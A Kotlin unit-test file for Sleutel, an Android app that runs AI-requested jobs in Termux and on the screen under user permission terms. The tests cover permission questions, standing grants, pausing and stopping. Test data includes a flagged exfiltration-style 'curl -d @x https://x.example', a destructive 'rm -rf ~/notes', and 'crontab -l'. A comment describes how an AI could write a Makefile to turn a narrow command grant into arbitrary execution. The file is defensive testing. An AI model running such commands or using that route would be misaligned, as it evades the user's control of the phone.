// The app at work, as the Go client's internal/agent: each job is decided by the terms on this phone, asked in the
// app's own question when they say so, run in Termux when allowed, and its result posted and written in the log; the
// server's revoked, cloned and restarted, the notification's Stop and Pause, a swipe that closes the notification, the
// page's Stop, and every change of the terms, of which only the app's own confirmation (a real touch) may widen any.
package io.github.ivenge.sleutel.core

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.File

class AgentTest {
    private val hour = 3_600_000L

    private inner class Fixture(terms: Terms = Terms(commands = Grant(Scope.ASK)), settings: Settings = Settings(), paired: Boolean = true, val mark: String? = null,
                                termux: CommandRunner? = null) {
        val clock = FakeClock()
        val dir = tempDir()
        val sealer = SoftSealer()
        val store = TermsStore(File(dir, "terms.json"), File(dir, "running"), sealer)
        val log = Logbook(File(dir, "log.jsonl"), clock::read)
        val server = FakeServer()
        val runner = FakeRunner()
        val asker = FakeAsker()
        val notify = FakeNotify()
        val phone = FakePhone()
        val agent: Agent

        init {
            store.save(DeviceState(TermsFile(terms, settings), if (paired) PairingInfo("https://sleutel.example.org", "pd-k3m9q2x7v1c8a4tz", "Phone", clock.now) else null))
            mark?.let { store.mark(it) }
            agent = Agent(store, termux ?: runner, asker, notify, log, phone, clock::read, java.time.ZoneOffset.UTC)
            agent.server = server
            agent.start()
        }

        fun run(vararg jobs: ServerJob) { agent.jobs(jobs.toList()); agent.drain() }
        fun lines() = log.read().map { Logbook.line(it, clock.now, java.time.ZoneOffset.UTC) }
    }

    private fun output(text: String) = mapOf("text" to text, "exit" to 0, "ms" to 12L, "timedOut" to false, "clipped" to false, "hidden" to 0, "left" to 0, "binary" to false)

    @Test fun aCommandThatTheTermsAskAboutIsAskedThenRunInTermuxAndItsResultPosted() {
        val f = Fixture()
        f.run(job())
        val q = f.asker.asked.single()
        assertEquals("Sleutel asks to run a command", q.title)
        assertEquals(listOf("For the chat “Plan the trip”, from sleutel.example.org. What it prints goes to Anthropic.", "Termux, in ~:"), q.lines)
        assertEquals("git status", q.box!!.text)
        assertEquals(listOf("j-3f9k2m8qa1b2 git status 60000 true"), f.runner.runs)
        assertEquals(listOf("j-3f9k2m8qa1b2 asking", "j-3f9k2m8qa1b2 running"), f.server.states)
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "done", "decision" to "once", "output" to output("ok: git status")), f.server.last())
        assertEquals(listOf("Today 08:06   Plan the trip   Run commands   git status   Asked: allowed once   exit 0, 0.0 s"), f.lines())
        assertEquals("nothing is said of a command the person allowed at its question", emptyList<String>(), f.notify.said)
        assertNull("the mark of a running command is gone once it ended", f.store.marked())
    }

    @Test fun allowThisChatHoldsForTheNextCommandsOfThatChatOnly() {
        val f = Fixture()
        f.asker.answer = Answer.CHAT
        f.run(job(), job(id = "j-3f9k2m8qa1b3", command = "ls"), job(id = "j-3f9k2m8qa1b4", command = "ls", chat = "chat-2"))
        assertEquals("the second command of the chat is not asked, the one of another chat is", 2, f.asker.asked.size)
        assertEquals(listOf("chat", "chat", "chat"), f.server.results.map { it["decision"] })
        assertEquals(listOf("Sleutel ran “ls” for “Plan the trip” (allowed in this chat until Thu 08:21)."), f.notify.said)
        assertTrue(f.lines()[0].endsWith("Asked: allowed this chat for 15 minutes   exit 0, 0.0 s"))
        assertTrue(f.lines()[1].endsWith("Chat grant   exit 0, 0.0 s"))
        val risky = job(id = "j-3f9k2m8qa1b5", command = "crontab -l")
        f.asker.answer = Answer.NO
        f.run(risky)
        assertEquals("a command the risk list flags is asked although the chat is allowed", 3, f.asker.asked.size)
        assertEquals("denied", f.server.last()["status"])
    }

    @Test fun whatAQuestionCanComeTo() {
        for ((answer, status, words) in listOf(Triple(Answer.NO, "denied", "Asked: not allowed"), Triple(Answer.TIMEOUT, "timeout", "No answer"), Triple(null, "stopped", "Stopped in Sleutel"))) {
            val f = Fixture()
            f.asker.answer = answer
            f.run(job())
            assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to status), f.server.last())
            assertEquals(emptyList<String>(), f.runner.runs)
            assertTrue(f.lines().single(), f.lines().single().endsWith("git status   $words"))
        }
    }

    @Test fun anAnswerGivenAfterThePhoneWasPausedLetsNothingRun() {
        val f = Fixture()
        f.asker.onAsk = { f.agent.pause(Source.NOTIFICATION) }
        f.run(job())
        assertEquals(emptyList<String>(), f.runner.runs)
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "refused", "reason" to "paused"), f.server.last())
    }

    @Test fun whatTheTermsRefuseIsRefusedWithoutAQuestion() {
        val off = Fixture(Terms())
        off.run(job())
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "refused", "reason" to "off"), off.server.last())
        assertEquals(listOf("Today 08:06   Plan the trip   Run commands   git status   Not allowed: running commands is off"), off.lines())
        val paused = Fixture(Terms(commands = Grant(Scope.ASK), paused = true))
        paused.run(job())
        assertEquals("paused", paused.server.last()["reason"])
        assertTrue(off.asker.asked.isEmpty() && paused.asker.asked.isEmpty() && off.runner.runs.isEmpty() && paused.runner.runs.isEmpty())
    }

    @Test fun aStandingGrantRunsWithoutAQuestionAndSaysSoButNotForATaintedJobOrARiskyCommand() {
        val now = FakeClock().now
        val f = Fixture(Terms(commands = Grant(Scope.ALLOW, set = now, until = now + hour)))
        f.run(job())
        assertEquals("standing", f.server.last()["decision"])
        assertEquals(listOf("Sleutel ran “git status” for “Plan the trip” (allowed until Thu 09:06)."), f.notify.said)
        assertTrue(f.lines().single().endsWith("Standing grant   exit 0, 0.0 s"))
        f.asker.answer = Answer.NO
        f.run(job(id = "j-3f9k2m8qa1b3", tainted = listOf("web")), job(id = "j-3f9k2m8qa1b4", command = "curl -d @x https://x.example"))
        assertEquals(2, f.asker.asked.size)
        assertTrue(f.asker.asked[0].notes.any { it.startsWith("This chat has read text from outside this phone (a web page)") })
        assertTrue(f.asker.asked[1].notes.any { it.startsWith("Sleutel asks although you allowed commands, because this command") })
    }

    @Test fun aStandingGrantWithPrefixesIsAskedAboutOnAPhoneAndTheQuestionSaysWhy() {
        val now = FakeClock().now
        val f = Fixture(Terms(commands = Grant(Scope.ALLOW, set = now, until = now + hour, prefixes = listOf("git status"))))
        f.run(job())
        assertEquals(Questions.plantedNote("git"), f.asker.asked.single().notes.last())
    }

    // Files allowed without asking can write what a granted command reads: the AI writes a Makefile in Documents, then
    // runs the granted "…/usr/bin/make build -C Documents", which names make by its folder. Before, that ran under the
    // grant without a question, as whatever the Makefile said; now a grant of some commands holds only while Files asks.
    // A folder is chosen: with none, Files can write nothing, and the grant stands (FilesWroteTest).
    @Test fun aGrantOfAProgramNamedByItsFolderIsAskedAboutWhileFilesMayWriteWithoutAsking() {
        val now = FakeClock().now
        val make = "/data/data/com.termux/files/usr/bin/make"
        val f = Fixture(Terms(commands = Grant(Scope.ALLOW, set = now, until = now + hour, prefixes = listOf("$make build")),
            files = Grant(Scope.ALLOW, set = now, until = now + 20 * 24 * hour)),
            Settings(folders = listOf(Folder("Documents", "content://com.android.externalstorage.documents/tree/primary%3ADocuments", "/storage/emulated/0/Documents"))))
        f.asker.answer = Answer.NO
        f.run(job(command = "$make build -C /storage/emulated/0/Documents"))
        assertEquals("denied", f.server.last()["status"])
        assertTrue(f.runner.runs.isEmpty())
        assertEquals("Sleutel asks although you allowed commands that start with “$make”, because Files may write in your folders without asking now, and a file there can change what “$make” does.",
            f.asker.asked.single().notes.last())
        // A chat grant of Files in any chat counts too: the server names the chat of a job.
        val cur = f.agent.state().terms
        assertNull(f.agent.changeTerms(cur.copy(terms = cur.terms.copy(files = Grant(Scope.ASK))), Source.APP))
        f.agent.grants.add("chat-2", Kind.FILES, f.clock.now, 15 * 60_000L)
        f.run(job(id = "j-3f9k2m8qa1b3", command = "$make build -C /storage/emulated/0/Documents"))
        assertEquals("denied", f.server.last()["status"])
        assertEquals(2, f.asker.asked.size)
        // Files asking every time: the grant holds again, for the program the person named by its folder.
        f.agent.grants.endAll()
        f.run(job(id = "j-3f9k2m8qa1b4", command = "$make build -C /storage/emulated/0/Documents"))
        assertEquals("standing", f.server.last()["decision"])
        assertEquals(2, f.asker.asked.size)
    }

    @Test fun commandsNeedTermuxAndTheResultSaysHow() {
        val f = Fixture()
        f.runner.next = { Ran(null, refusal = Termux.Refusal("no-termux", Termux.NO_TERMUX)) }
        f.run(job())
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "refused", "reason" to "no-termux", "words" to Termux.NO_TERMUX), f.server.last())
        assertTrue(f.lines().single().endsWith("Not allowed: " + Termux.NO_TERMUX))
        f.runner.next = { Ran(RunOutput("", -1, 2000, timedOut = true, clipped = false, hidden = 0, binary = false), words = Termux.MAY_STILL_RUN) }
        f.run(job(id = "j-3f9k2m8qa1b3"))
        assertEquals(Termux.MAY_STILL_RUN, f.server.last()["words"])
        assertTrue(f.lines().last(), f.lines().last().endsWith("exit -1, 2.0 s, stopped at its time limit, the command may still be running in Termux"))
    }

    @Test fun anErrorOfTermuxThatIsNoRefusalFailsTheJobWithTermuxsWords() {
        val f = Fixture()
        f.runner.next = { Ran(null, refusal = Termux.Refusal("failed", "Termux said: the working folder does not exist")) }
        f.run(job())
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "failed", "words" to "Termux said: the working folder does not exist"), f.server.last())
        assertTrue(f.lines().single().endsWith("Asked: allowed once   Failed: Termux said: the working folder does not exist"))
    }

    @Test fun theScreenAndTappingWaitForTheAccessibilityServiceAndABatchIsReadFirst() {
        val f = Fixture(Terms(commands = Grant(Scope.ASK), screen = Grant(Scope.ASK), input = Grant(Scope.ASK)))
        f.run(job(act = mapOf("do" to "screenshot")))
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "refused", "reason" to "no-accessibility", "words" to Texts.stepWords("no-accessibility")), f.server.last())
        f.run(job(id = "j-3f9k2m8qa1b3", act = mapOf("do" to "batch", "steps" to listOf(mapOf("do" to "left_click", "coordinate" to listOf(1L, 2L))))))
        assertEquals("no-accessibility", f.server.last()["reason"])
        f.run(job(id = "j-3f9k2m8qa1b4", act = mapOf("do" to "batch", "steps" to listOf(mapOf("do" to "middle_click", "coordinate" to listOf(1L, 2L))))))
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b4", "status" to "refused", "reason" to "bad-job", "words" to "Action 1: A phone has no middle button."), f.server.last())
        val off = Fixture()
        off.run(job(act = mapOf("do" to "screenshot")), job(id = "j-3f9k2m8qa1b3", act = mapOf("do" to "batch", "steps" to listOf(mapOf("do" to "type", "text" to "hi")))))
        assertEquals(listOf("off", "off"), off.server.results.map { it["reason"] })
        assertEquals(listOf("Not allowed: seeing the screen is off", "Not allowed: tapping and typing is off"), off.log.read().map { it.decision })
        assertTrue(f.asker.asked.isEmpty() && off.asker.asked.isEmpty())
    }

    @Test fun aJobThePhoneDoesNotKnowIsRefusedAsBadJob() {
        val f = Fixture()
        f.run(job(act = mapOf("do" to "dance")), job(id = "j-3f9k2m8qa1b3", command = "  "), job(id = "j-abc", command = "ls"), job(id = "j-3f9k2m8qa1b4", act = mapOf("do" to "files")))
        assertEquals(listOf("bad-job", "bad-job", "bad-job", "off"), f.server.results.map { it["reason"] })
        assertTrue("a job id that could not name a file in Termux runs nothing", f.runner.runs.isEmpty())
    }

    @Test fun thePagesStopEndsACommandAndAJobThatWaitsNeverRuns() {
        val f = Fixture(Terms(commands = Grant(Scope.ALLOW, set = FakeClock().now, until = FakeClock().now + hour)))
        f.runner.holdUntilStopped = true
        f.agent.jobs(listOf(job(), job(id = "j-3f9k2m8qa1b3")))
        val worker = Thread { f.agent.drain() }.also { it.start() }
        waitFor("the command to start") { f.runner.started }
        assertEquals("a running command puts the phone's notification at work", "Sleutel client: running a command for the chat “Plan the trip”.", f.agent.status().second)
        f.agent.cancel(listOf("j-3f9k2m8qa1b3", "j-3f9k2m8qa1b2"))
        worker.join(5000)
        assertEquals(1, f.runner.runs.size)
        assertEquals(listOf("stopped", "stopped"), f.server.results.map { it["status"] })
        assertEquals(listOf("j-3f9k2m8qa1b2", "j-3f9k2m8qa1b3"), f.server.results.map { it["job"] })
        assertTrue(f.lines().first().endsWith("Standing grant   Stopped in Sleutel"))
        f.agent.cancel(listOf("j-3f9k2m8qa1b2", "j-zzzzzzzzzzzz"))
        assertEquals("a cancel of a job that ended gets its result again, of one never seen a stopped",
            listOf("stopped" to "j-3f9k2m8qa1b2", "stopped" to "j-zzzzzzzzzzzz"), f.server.results.drop(2).map { it["status"] to it["job"] })
    }

    @Test fun aStopWhileTheQuestionIsOpenClosesIt() {
        val f = Fixture()
        f.asker.waitForStop = true
        f.agent.jobs(listOf(job()))
        val worker = Thread { f.agent.drain() }.also { it.start() }
        waitFor("the question") { f.asker.asked.isNotEmpty() }
        assertEquals("Sleutel client: asking you about the chat “Plan the trip”.", f.agent.status().second)
        f.agent.cancel(listOf("j-3f9k2m8qa1b2"))
        worker.join(5000)
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "stopped"), f.server.last())
    }

    @Test fun theNotificationsStopEndsWhatRunsAndPausesAndItsPauseAndASwipePause() {
        val f = Fixture(Terms(commands = Grant(Scope.ALLOW, set = FakeClock().now, until = FakeClock().now + hour)))
        f.runner.holdUntilStopped = true
        f.agent.jobs(listOf(job()))
        val worker = Thread { f.agent.drain() }.also { it.start() }
        waitFor("the command to start") { f.runner.started }
        f.agent.stopNow()
        worker.join(5000)
        assertEquals("stopped", f.server.last()["status"])
        assertTrue(f.agent.state().terms.terms.paused)
        assertEquals(listOf(Texts.STOPPED), f.notify.said)
        assertTrue(f.lines().any { it.endsWith("(stop)   Stopped and paused") })
        val g = Fixture()
        g.agent.swipedAway()
        assertTrue(g.agent.state().terms.terms.paused)
        assertEquals(listOf(Texts.SWIPED_AWAY), g.notify.said)
        assertEquals(Texts.state(State.Paused, "sleutel.example.org"), g.agent.status().second)
        assertTrue(g.lines().single(), g.lines().single().endsWith("(terms)   Paused (by closing the notification)"))
    }

    @Test fun whatTheServerSaysOfThePhone() {
        val f = Fixture()
        f.agent.restarted("j-3f9k2m8qa1b2")
        assertTrue(f.agent.state().terms.terms.paused)
        assertEquals(listOf(Texts.RESTARTED), f.notify.said)
        val c = Fixture()
        c.agent.cloned()
        assertEquals(true, c.agent.report()["paused"])
        assertEquals(listOf("Two programs answer as “Phone”. Its key may have been copied. Unpair it, then pair it again."), c.notify.said)
        val r = Fixture()
        r.agent.revoked()
        assertNull(r.agent.state().pairing)
        assertEquals(TermsFile.defaults(), r.agent.state().terms)
        assertEquals(listOf(Texts.UNPAIRED), r.notify.said)
        assertNull("the key is forgotten with the pairing", r.store.load().first.pairing)
    }

    @Test fun aPhoneThatEndedWhileACommandRanStartsPausedAndSoDoesOneWhoseTermsAnotherProgramChanged() {
        val f = Fixture(mark = "j-3f9k2m8qa1b2")
        assertTrue(f.agent.state().terms.terms.paused)
        assertEquals(listOf(Texts.RESTARTED), f.notify.said)
        val dir = tempDir()
        val store = TermsStore(File(dir, "terms.json"), File(dir, "running"), SoftSealer())
        store.save(DeviceState(TermsFile(Terms(commands = Grant(Scope.ASK)), Settings()), null))
        File(dir, "terms.json").writeText(File(dir, "terms.json").readText().replace("ask", "allow"))
        val notify = FakeNotify()
        val a = Agent(store, FakeRunner(), FakeAsker(), notify, Logbook(File(dir, "log.jsonl")), FakePhone(), FakeClock()::read)
        a.start()
        assertEquals(TermsFile.defaults().off(), a.state().terms)
        assertEquals(listOf(Texts.CHANGED_BY_OTHER), notify.said)
    }

    @Test fun whatThePhoneReportsAndWhatItsNotificationSays() {
        val now = FakeClock().now
        val f = Fixture(Terms(commands = Grant(Scope.ALLOW, set = now, until = now + hour), screen = Grant(Scope.ASK)))
        assertEquals(mapOf("terms" to mapOf("commands" to "allow", "input" to "off", "files" to "off", "screen" to "ask"), "standing" to mapOf("commands" to now + hour),
            "paused" to false, "locked" to false, "shell" to "bash", "workdir" to "~", "can" to listOf("commands")), f.agent.report())
        f.phone.locked = true
        assertEquals(true, f.agent.report()["locked"])
        assertEquals(State.NotConnected to "Sleutel client: not connected; trying again.", f.agent.status())
        f.agent.connected(true)
        assertEquals(State.Idle to "Sleutel client: connected to sleutel.example.org. Nothing is happening.", f.agent.status())
        assertEquals("the notification is told of each change", "Sleutel client: connected to sleutel.example.org. Nothing is happening.", f.notify.lines.last())
    }

    @Test fun narrowingWorksAtOnceAndWideningOnlyAfterTheAppsOwnConfirmation() {
        val f = Fixture()
        val cur = f.agent.state().terms
        assertNull(f.agent.changeTerms(cur.copy(terms = cur.terms.copy(commands = Grant(Scope.OFF))), Source.APP))
        assertTrue("a narrowing asks nothing", f.asker.confirms.isEmpty())
        assertEquals(Scope.OFF, f.agent.state().terms.terms.commands.scope)
        assertTrue(f.lines().single().endsWith("(terms)   Run commands: Ask every time → Off (in this app)"))
        f.asker.confirmAnswer = false
        val ask = f.agent.state().terms.let { it.copy(terms = it.terms.copy(commands = Grant(Scope.ASK))) }
        assertEquals(Agent.NOT_CHANGED, f.agent.changeTerms(ask, Source.APP))
        assertEquals(Scope.OFF, f.agent.state().terms.terms.commands.scope)
        assertEquals(Confirmation("Change what Sleutel may do on this phone?", listOf("Let Sleutel ask you here before it may run commands?"), "Allow", "Cancel"), f.asker.confirms.single())
        f.asker.confirmAnswer = true
        assertNull(f.agent.changeTerms(ask, Source.APP))
        assertEquals(Scope.ASK, f.agent.state().terms.terms.commands.scope)
        assertEquals("a notification's action can only narrow", Agent.WIDEN_IN_APP, f.agent.changeTerms(ask.copy(settings = ask.settings.copy(questionSeconds = 120)), Source.NOTIFICATION))
    }

    @Test fun nothingWidensWhileSleutelWorksHereOrWithin30SecondsAfter() {
        val f = Fixture()
        f.run(job())
        val wider = f.agent.state().terms.let { it.copy(settings = it.settings.copy(chatMinutes = 60)) }
        assertEquals(TermsChange.BUSY, f.agent.changeTerms(wider, Source.APP))
        assertEquals("Wait until Sleutel is done here (or stop it in its notification), then change this.", TermsChange.BUSY)
        f.clock.now += 31_000
        assertNull(f.agent.changeTerms(wider, Source.APP))
        assertEquals(60, f.agent.state().terms.settings.chatMinutes)
    }

    @Test fun seeingTheScreenOrTappingWithoutAskingIsNotOfferedBeforeThePhoneCanShowThatItActs() {
        val f = Fixture()
        val cur = f.agent.state().terms
        val now = f.clock.now
        assertEquals("Sleutel cannot show here when it acts, so it does not see the screen without asking.",
            f.agent.changeTerms(cur.copy(terms = cur.terms.copy(screen = Grant(Scope.ALLOW, set = now, until = now + hour))), Source.APP))
        assertFalse(f.agent.standing(Kind.SCREEN)); assertFalse(f.agent.standing(Kind.INPUT)); assertTrue(f.agent.standing(Kind.COMMANDS))
        assertTrue(f.asker.confirms.isEmpty())
    }

    @Test fun resumeIsAskedInTheAppsOwnWindow() {
        val f = Fixture(Terms(commands = Grant(Scope.ASK), paused = true))
        assertNull(f.agent.resume())
        assertEquals(Confirmation(Texts.RESUME_QUESTION, emptyList(), "Resume", "Stay paused"), f.asker.confirms.single())
        assertFalse(f.agent.state().terms.terms.paused)
    }

    @Test fun unpairingSaysByeAndForgetsTheKeyAndTheTermsWhetherOrNotTheServerHeard() {
        val f = Fixture()
        assertNull(f.agent.unpair())
        assertEquals(1, f.server.byes)
        assertNull(f.agent.state().pairing)
        val g = Fixture()
        g.server.byeFails = true
        assertEquals("Sleutel could not be reached. Unpair “Phone” there too: Settings › Computer › Paired devices.", g.agent.unpair())
        assertNull(g.agent.state().pairing)
        assertTrue(g.lines().last().endsWith("(pairing)   Unpaired on this phone"))
    }

    @Test fun aNewPairingStartsWithEverythingOff() {
        val f = Fixture(Terms(commands = Grant(Scope.ASK)), paired = false)
        f.agent.setPairing(PairingInfo("https://sleutel.example.org", "pd-k3m9q2x7v1c8a4tz", "Phone", f.clock.now))
        assertEquals(TermsFile.defaults(), f.agent.state().terms)
        assertNotNull(f.store.load().first.pairing)
        assertTrue(f.lines().single().endsWith("(pairing)   Paired with sleutel.example.org as “Phone”"))
    }

    /** A server whose answer to a job's "running" comes late, as one over a slow network does. */
    private class SlowRunning(private val inner: FakeServer) : Server by inner {
        val atRunning = java.util.concurrent.CountDownLatch(1)
        val goOn = java.util.concurrent.CountDownLatch(1)
        override fun state(job: String, state: String, step: Int?): List<String> {
            if (state == "running") { atRunning.countDown(); goOn.await(10, java.util.concurrent.TimeUnit.SECONDS) }
            return inner.state(job, state, step)
        }
    }

    private fun whileTheServerHearsItStarts(act: (Agent) -> Unit): Fixture {
        val now = FakeClock().now
        val f = Fixture(Terms(commands = Grant(Scope.ALLOW, set = now, until = now + hour)))
        val slow = SlowRunning(f.server)
        f.agent.server = slow
        val worker = Thread { f.run(job()) }.apply { start() }
        assertTrue(slow.atRunning.await(10, java.util.concurrent.TimeUnit.SECONDS))
        act(f.agent)
        slow.goOn.countDown()
        worker.join(10_000)
        return f
    }

    @Test fun stopInTheNotificationWhileTheServerHearsThatACommandStartsLetsNothingRun() {
        val f = whileTheServerHearsItStarts { it.stopNow() }
        assertEquals("nothing runs after Stop", emptyList<String>(), f.runner.runs)
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "stopped"), f.server.last())
        assertTrue(f.agent.state().terms.terms.paused)
    }

    @Test fun aPauseWhileTheServerHearsThatACommandStartsLetsNothingRun() {
        val f = whileTheServerHearsItStarts { it.pause(Source.NOTIFICATION) }
        assertEquals("nothing runs after Pause", emptyList<String>(), f.runner.runs)
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "refused", "reason" to "paused"), f.server.last())
    }

    /** Termux whose first call, the folder of the pid files, answers only when the test says, as a Termux that is not yet running does. */
    private class SlowFolder : TermuxPort {
        val calls = java.util.concurrent.CopyOnWriteArrayList<String>()
        val atFolder = java.util.concurrent.CountDownLatch(1)
        val goOn = java.util.concurrent.CountDownLatch(1)
        override fun send(call: TermuxCall, id: String, onResult: (TermuxResult) -> Unit): Termux.Refusal? {
            calls += id
            if (id == "prepare") Thread { atFolder.countDown(); goOn.await(10, java.util.concurrent.TimeUnit.SECONDS); onResult(TermuxResult(exitCode = 0, err = Termux.ERR_NONE)) }.start()
            else onResult(TermuxResult(stdout = "", stderr = "", exitCode = 0, err = Termux.ERR_NONE))
            return null
        }
    }

    // The first command after each start of the app waits for Termux to make its folder, which can take seconds.
    private fun whileTermuxMakesItsFolder(act: (Agent) -> Unit): Pair<Fixture, SlowFolder> {
        val now = FakeClock().now
        val t = SlowFolder()
        val f = Fixture(Terms(commands = Grant(Scope.ALLOW, set = now, until = now + hour)), termux = TermuxRunner(t, FakeClock()::read))
        val worker = Thread { f.run(job(command = "rm -rf ~/notes")) }.apply { start() }
        assertTrue(t.atFolder.await(10, java.util.concurrent.TimeUnit.SECONDS))
        act(f.agent)
        t.goOn.countDown()
        worker.join(20_000)
        return f to t
    }

    @Test fun stopInTheNotificationWhileTermuxMakesItsFolderSendsNoCommandToTermux() {
        val (f, t) = whileTermuxMakesItsFolder { it.stopNow() }
        assertEquals("nothing goes to Termux after Stop", listOf("prepare"), t.calls)
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "stopped"), f.server.last())
        assertTrue(f.agent.state().terms.terms.paused)
    }

    @Test fun aPauseWhileTermuxMakesItsFolderSendsNoCommandToTermux() {
        val (f, t) = whileTermuxMakesItsFolder { it.pause(Source.NOTIFICATION) }
        assertTrue(f.agent.state().terms.terms.paused)
        assertEquals("nothing goes to Termux after Pause", listOf("prepare"), t.calls)
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "refused", "reason" to "paused"), f.server.last())
    }

    @Test fun commandsTurnedOffWhileTermuxMakesItsFolderSendNoCommandToTermux() {
        val (f, t) = whileTermuxMakesItsFolder { a -> a.state().terms.let { assertNull(a.changeTerms(it.copy(terms = it.terms.copy(commands = Grant(Scope.OFF))), Source.APP)) } }
        assertEquals("nothing goes to Termux after Off", listOf("prepare"), t.calls)
        assertEquals("refused", f.server.last()["status"])
    }

    @Test fun whileAndroidShowsNoneOfTheAppsNotificationsAStandingGrantRunsNothingUnseen() {
        val now = FakeClock().now
        val f = Fixture(Terms(commands = Grant(Scope.ALLOW, set = now, until = now + hour)))
        f.phone.notifies = false
        f.asker.answer = Answer.TIMEOUT // its question cannot be announced either
        f.run(job())
        assertEquals("nothing runs without a sign", emptyList<String>(), f.runner.runs)
        assertEquals(1, f.asker.asked.size)
        assertFalse("the question does not say it asks for a prefix", f.asker.asked.single().notes.any { it.startsWith("Sleutel asks although you allowed commands that start") })
        assertEquals(mapOf("job" to "j-3f9k2m8qa1b2", "status" to "timeout"), f.server.last())
        f.phone.notifies = true
        f.run(job(id = "j-3f9k2m8qa1b3"))
        assertEquals("once Android shows them again, the standing grant holds", "standing", f.server.last()["decision"])
    }
}
